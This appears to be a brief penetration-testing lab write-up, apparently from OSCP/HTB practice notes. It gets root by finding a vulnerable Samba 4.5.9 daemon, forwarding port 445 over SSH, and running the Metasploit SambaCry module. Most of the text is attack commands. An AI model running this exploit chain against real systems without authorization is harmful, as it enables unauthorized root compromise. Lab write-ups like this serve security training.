# 101 tomcat root

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/101-tomcat_root.pdf`
> Category: `web`

ROOT PART .101:

> ps aux
------------------------------------------------
PROCESS :
------------------------------------------------
root /usr/local/samba/sbin/smbd -D -s /smb.conf

> /usr/local/samba/sbin/smbd -V
Version 4.5.9

-------------------------------------------------
Open new terminal in kali and do it ssh local port foward

> ssh -L 445:127.0.0.1:445 tomcat8@ip

--------------------------------------------------
Open another new terminal on kali metasploit:

(SambaCry RCE Exploit)

> use linux/samba/is_known_pipename

> set rhost 127.0.0.1

> run

get root




           telegram : @goldfinch12 Discord: goldfinch#9798 RF: gosh
